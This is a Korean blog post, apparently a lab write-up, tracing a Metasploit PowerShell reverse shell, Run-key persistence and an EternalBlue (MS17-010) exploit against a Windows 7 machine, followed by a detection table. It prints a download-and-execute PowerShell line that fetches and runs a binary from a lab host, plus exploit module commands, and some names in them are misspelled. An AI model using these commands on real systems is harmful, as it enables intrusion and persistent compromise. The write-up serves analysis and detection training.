---
layout: post
title: "Metasploit 기반 Windows 7 PowerShell 역방향 셸과 EternalBlue(MS17-010) 분석"
date: 2026-12-17
permalink: /posts/powershell-reverse-shell-persistence-analysis/
pin: true
categories: ["cyber-security", "OS", "Network"]
notion_source: "https://app.notion.com/p/powershell-438aa16a5aa4801b8c18cb408041e023"
---

# Metasploit 기반 Windows 7 PowerShell 역방향 셸과 EternalBlue(MS17-010) 분석

> 이 문서는 격리된 실습 환경에서 수집한 화면을 바탕으로 실행 흐름과 흔적을 정리한 기록이다. 스크린샷에서 확인되는 동작을 중심으로 작성했으며, 확인되지 않은 동작은 추정으로 단정하지 않는다.

## 1. 실습 개요

이번 실습에서는 Kali Linux의 Metasploit을 이용해 Windows 7 대상에서 PowerShell 기반 역방향 TCP 셸이 연결되는 과정을 관찰했다. 이어서 Windows 레지스트리의 자동 실행 항목을 확인하고, 재부팅 이후에도 `putty.exe` 프로세스가 나타나는지 Process Explorer로 확인했다.

여기서 흔히 '악성코드 주입'이라고 부를 수 있지만, 현재 스크린샷이 직접 보여주는 것은 **PowerShell 페이로드 실행과 명령 셸 연결, Run 키를 이용한 자동 실행**이다. 다른 프로세스의 메모리에 코드를 삽입하는 전형적인 프로세스 인젝션(API 기반 원격 스레드 생성 등)이 수행됐다는 증거는 이 화면들에서 확인되지 않는다.

### 실습 환경

| 구분 | 관찰된 값 |
| --- | --- |
| 공격/리스너 시스템 | Kali Linux |
| Kali 주소 | 192.168.2.50 |
| 대상 시스템 | Windows 7 |
| 대상 주소 | 192.168.2.181 |
| 역방향 TCP 포트 | 4444 |
| 대상 OS 표시 | Windows 7 Ultimate, 빌드 7601, Service Pack 1 |
| 주요 도구 | Metasploit, Regshot, Process Explorer, HFS |

### 전체 흐름

1. Kali에서 PowerShell 기반 역방향 셸 페이로드 파일을 준비한다.
2. Metasploit의 핸들러가 Kali의 TCP 포트에서 연결을 기다린다.
3. Windows 7에서 배치 파일이 실행되고, 대상이 Kali로 역방향 연결을 맺는다.
4. 연결이 성립하면 Metasploit에 대상 Windows의 명령 셸 세션이 표시된다.
5. 별도로 레지스트리 Run 항목과 `C:\\putty.exe` 파일을 확인한다.
6. Windows를 재시작한 뒤 Process Explorer에서 `putty.exe`가 다시 나타나는지 관찰한다.
7. 별도의 화면에서는 MS17-010(EternalBlue) 실습을 수행해 추가 명령 셸 세션이 열린 것을 확인한다.

## 1.1 PowerShell 다운로드 및 실행 흔적 분석

PowerShell-1.bat 파일에 작성된 파워셀 악성코드를 분석한다.
<img width="837" height="484" alt="image" src="https://github.com/user-attachments/assets/54a6de69-a1bc-4bd5-9f3e-28d5c83820bb" />

PowerShell-1.bat
```
PowerShell (New-Object 
System.Net.WebClient).DonwloadFile("http://192.168.2.182/updater.exe", "c:/putty.exe");(New-Object -com Shell.Application).ShellExecute("c:/putty.exe");
```
192.168.2.182로부터 updater.exe 파일을 다운로드하여 C 드라이브에 putty.exe 이름으로 저장한다. 그리고 putty.exe를 실행한다.

2. procexp를 실행하고 Powrshell.bat을 실행항 후 프로세스 동작 관련 내용을 확인한다.
   <img width="706" height="61" alt="image" src="https://github.com/user-attachments/assets/f7b9670c-6f14-4479-b481-8f1e7e40734f" />
   <img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/39465096-be59-4487-a274-0bc75ff5293f" />

3. C 드라이브에 다룬된 putty.exe를 확인하고 삭제한다.

## 1.3 wirehshark를 통한 원격서버 접속
<img width="1001" height="309" alt="image" src="https://github.com/user-attachments/assets/761e405b-6eeb-426b-9337-2cb962a4854b" />

TCP 연결을 실행하고 GET 메서드를 통해 updater.exe 파일을 요청하고 다운로드 하였다.

SysAnalyzer의 debug.log를 확인하여 다운로드한 putty.exe를 실행한것을 확인한다.

<img width="887" height="301" alt="image" src="https://github.com/user-attachments/assets/27a08478-b263-4c93-bc31-822a89f7f81a" />

C 드라이브에 다운로드한 putty.exe 파일을 다운로드하였기 때문에 dirwatch.log에도 기록된다.
<img width="1031" height="340" alt="image" src="https://github.com/user-attachments/assets/4044deb1-0e25-41b0-99fa-f12d91e961e3" />



## 2. Regshot을 이용한 변경 사항 비교

1. PowerShell-2.bat 파일에 작성된 파워셀 악성코드를 분석한다.
PowerShell-2.bat
<img width="1247" height="267" alt="image" src="https://github.com/user-attachments/assets/ac90e22a-c341-4212-9b44-620f27eb5c56" />

reg add 윈도우 명령을 통해 C 드라이브에 putty.exe를 실행하는 레지스트리 키 값을 생성한다.

2.RegShot을 통해 레지스트리 1차 스냅샷을 찍는다
![분석 이미지 1](/assets/images/powershell-reverse-shell/001.png)

3.PowerShell-2.bat 파일을 실행한다
4.Regshot을 통해 레지스트리 2차 스냅샷을 실행하고 비교한다.

![분석 이미지 2](/assets/images/powershell-reverse-shell/002.png)

5.윈도우 레지스트리에 MalService 키값이 생성되었는지 확인한다. 
<img width="1243" height="431" alt="image" src="https://github.com/user-attachments/assets/c41be153-9c0f-4b40-a0d3-04f74c83896b" />

`HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run`

값의 데이터는 `cmd /c PowerShell ... ShellExecute('c:\\putty.exe')` 형태로 표시된다. 즉, Windows 로그인 시 Run 키가 명령을 실행하고, PowerShell과 COM 기반 ShellExecute를 거쳐 `C:\\putty.exe`를 시작하도록 구성한 흔적이다.

레지스트리 편집기 화면에서는 다음 위치의 Malservice 값이 확인된다.
<img width="851" height="185" alt="image" src="https://github.com/user-attachments/assets/0ab5a5f2-7d87-40f1-b665-4bb6ac28c026" />
Run 키는 Windows 로그인 시 등록된 프로그램을 자동 실행하는 위치이며, 여기에 등록되면 윈도우에서 로그온을 할때마다 서비스가 올라탈 수 있다.

이 동작은 MITRE ATT&CK의 T1547.001 - Registry Run Keys / Startup Folder에 해당하는 지속성 기법과 연결된다.


## 재부팅 이후 지속성 확인

Windows 재시작 화면을 통해 재부팅 과정을 확인했다.
<img width="949" height="586" alt="image" src="https://github.com/user-attachments/assets/9adb7eb3-0400-4503-840a-ec0f2f7d8d2e" />
재시작 이후 Process Explorer 화면에서도 putty.exe 파일이 실행된다. 로그인 이후 자동 실행이 된것을 확인할 수 있다.
<img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/c76d3bd1-029a-4ed5-a885-5ae39d4d3a05" />


## 3. PowerShell 역방향 셸 준비

1. Kali 에서 PowerShell-3.bat 파워쉘 악성코드 파일을 제작하고 WIndow7에 복사한다.
2. `cmd/windows/reverse_powershell` 유형의 페이로드를 준비하고, 콜백 주소를 `192.168.2.50`, 포트를 `4444`로 설정한다 .

<img width="749" height="522" alt="image" src="https://github.com/user-attachments/assets/dd4284e0-f4fb-484f-b193-e8603d8f9128" />


3.이후 콘솔에서는 multi/handler를 사용하고 동일한 페이로드 유형과 리스너 주소·포트를 설정한 상태에서 역방향 TCP 연결을 기다린다.

<img width="723" height="514" alt="image" src="https://github.com/user-attachments/assets/0773297a-44ab-448f-83de-52f775e3cd3f" />


4. Window7에서 PowerShell-3.bat 파일을 실행한다.
5. kali에서 WIndow7이 Reverset TCP로 연결되었는지 확인한다.
<img width="635" height="520" alt="image" src="https://github.com/user-attachments/assets/f30baa6b-bb6b-4253-ba55-ebcdc958dcd8" />

6. Notepat++을 이용하여 PowerShell-3.bat 파일에 작성된 파워셀 코드를 확인한다.
   <img width="1092" height="669" alt="image" src="https://github.com/user-attachments/assets/ad240d8f-cc98-4b15-bcba-ab3b021e9266" />

화면에 기록된 PowerShell 스크립트의 핵심 동작은 다음과 같다.

- 숨김 창 및 프로필 미로드 옵션을 사용해 PowerShell을 시작한다.
- `System.Net.Sockets.TcpClient` 객체를 이용해 지정된 리스너에 TCP 연결을 요청한다.
- 대상에서 `cmd.exe` 프로세스를 시작한다.
- 표준 입력과 표준 출력을 리디렉션한다.
- TCP 스트림으로 수신한 데이터를 명령 셸의 입력으로 전달하고, 명령 셸의 출력을 다시 네트워크 스트림으로 전달한다.

즉, PowerShell 자체가 모든 명령을 처리하는 구조라기보다 PowerShell이 TCP 통신과 입출력 중계를 담당하고, 실제 명령 처리는 자식 `cmd.exe`가 수행하는 구조다.

이 흐름은 MITRE ATT&CK의 PowerShell 실행 기법인 T1059.001 - PowerShell과 관련된다.





## 4. 별도 실습: MS17-010(EternalBlue)

이터널블루(EternalBlue)는 Windows의 SMBv1(서버 메시지 블록 버전 1) 프로토콜 결함(대표적으로 CVE-2017-0144, MS17-010 계열 CVE-2017-0143~0148)을 노려 원격 코드 실행을 유발하는 익스플로잇 도구로, 이터널블루 요약 페이지에서 개요와 영향 범위를 확인할 수 있다. 미국 국가안보국(NSA)이 개발한 것으로 알려져 있으며, 2017년 4월 해커 그룹 Shadow Brokers가 유출·공개한 뒤 같은 해 5월 워너크라이(WannaCry) 랜섬웨어 확산의 핵심 통로로 쓰였다.

다음 두 화면은 앞의 PowerShell 역방향 셸과 구분해야 하는 별도의 실습이다. Metasploit 콘솔에서 Windows SMB의 MS17-010 관련 모듈을 선택하고 대상 `192.168.2.181`  에게 exploit을 실행한다.

대상 OS는 Windows 7 이고, smb protocl 취약점을 가지고 있는 os이다.

1. Kali에서 WIndow7으로 MS17-010 EternelBlue 취약점을 이용한 Reverset TCP 공격을 실행하여 악성파일을 유입시키고 실행한다.

```
msfconsole -q
msf> use exploit/windows/smb/ms17_010_eternerblue
```
<img width="724" height="385" alt="image" src="https://github.com/user-attachments/assets/7cc2b398-fc26-4c0b-8d7e-22eb3e2b0f18" />

<img width="1476" height="728" alt="image" src="https://github.com/user-attachments/assets/033f4bdc-74ed-4bac-92e2-6639b9608f73" />

2. Reverset TCP 연결이 완료되었으면 다운로더로 동작하는 파워쉘 스크립트를 실행한다.

<img width="1077" height="361" alt="image" src="https://github.com/user-attachments/assets/1d057635-50df-45ee-83b6-ab691c3d0dff" />

3. Window7에서 Porcexp를 실행하여 putty.exe가 동작하고 있는지 확인한다
   <img width="1028" height="92" alt="image" src="https://github.com/user-attachments/assets/410b6b9f-020e-46aa-ba22-34e110b68d09" />

4. kali에서 reg add 윈도우 명령어를 통해 윈도우 레지스트리에 파워쉘 스크립트를 등록한다

   <img width="1077" height="501" alt="image" src="https://github.com/user-attachments/assets/fcee5df2-aa83-40ad-a2d8-c8ad29b38286" />


5. Window7에서 윈도우 레지스트리에 Malservice 키값이 생성되었는지 확인한다.

   HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\currentVersion\Run\Malservice

<img width="1243" height="431" alt="image" src="https://github.com/user-attachments/assets/8f203118-f339-4454-b04c-88085c41f54a" />

6. 재부팅 후 putty.exe가 실행되는지 확인한다.

   <img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/e500d89b-9d95-4292-b2ab-f76d24c0843b" />






## 5. 보안 관점의 분석과 탐지 포인트

이번 화면에서 확인되는 주요 흔적은 다음과 같다.

| 관찰 지점 | 확인할 흔적 | 분석 의미 |
| --- | --- | --- |
| 레지스트리 | HKLM의 CurrentVersion\\Run, 값 이름 Malservice | 로그인 자동 실행 지속성 |
| 파일 시스템 | C:\\putty.exe | 실행 파일 생성·배치 여부 |
| 프로세스 | cmd.exe, powershell.exe, putty.exe | 비정상적인 부모-자식 프로세스 관계 |
| PowerShell | 숨김 실행 및 프로필 미로드 옵션 | 사용자에게 보이지 않는 스크립트 실행 가능성 |
| 네트워크 | 대상에서 192.168.2.50:4444로 향하는 TCP 연결 | 역방향 셸 통신 흔적 |
| 재부팅 이후 | 로그인 뒤 putty.exe 재등장 | Run 키 기반 지속성 여부 확인 |

실제 분석에서는 다음 자료를 함께 수집하는 것이 좋다.

- Run 키의 값 이름, 데이터, 마지막 수정 시각
- `C:\\putty.exe`의 SHA-256 해시, 디지털 서명, PE 메타데이터
- 프로세스 생성 시각, PID, PPID, 전체 명령줄
- 대상과 리스너 사이의 TCP 연결 기록
- 재부팅 전후의 Regshot 결과와 Process Explorer 프로세스 트리

특히 Regshot 결과의 `LEGACY_PROCEXP152` 항목은 Process Explorer 관련 드라이버 흔적일 가능성이 있으므로, 악성 페이로드가 만든 Run 키와 별도로 분류해야 한다.


